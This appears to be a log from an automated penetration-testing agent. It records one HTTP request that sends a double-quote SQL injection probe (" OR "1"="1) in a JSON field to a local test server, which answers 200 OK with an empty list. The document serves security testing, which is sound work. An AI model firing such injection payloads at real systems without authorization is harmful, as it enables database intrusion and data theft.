# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-1-2
- **Identifier**: sqli_double_quote_and_true_tes
- **Call ID**: 3EQbR3TvdnZQCmcrSIDXD6IGTpN

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: '{"job_type": "\" OR \"1\"=\"1"}'
content-type: application/json
https: auto
method: POST
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8000/jobs
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8000/jobs)
[info] request packet (257 bytes):
POST /jobs HTTP/1.1
Host: 127.0.0.1:8000
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 31

{"job_type": "\" OR \"1\"=\"1"}
[info] remote 127.0.0.1:8000 is open
[info] dns: 188ns, connect: 209.444µs, server: 3.930344ms, total: 4.368933ms
[info] response: HTTP/1.1 200 OK (body size: 2)
[info] request packet [size:257] saved to /home/djx/yakit-projects/temp/http-request-436967278.txt
[info] response packet [size:126] saved to /home/djx/yakit-projects/temp/http-response-833167601.txt
[info] response packet (126 bytes):
HTTP/1.1 200 OK
date: Sat, 30 May 2026 04:02:07 GMT
server: uvicorn
content-type: application/json
Content-Length: 2

[]
``````````

## STDERR

(empty)
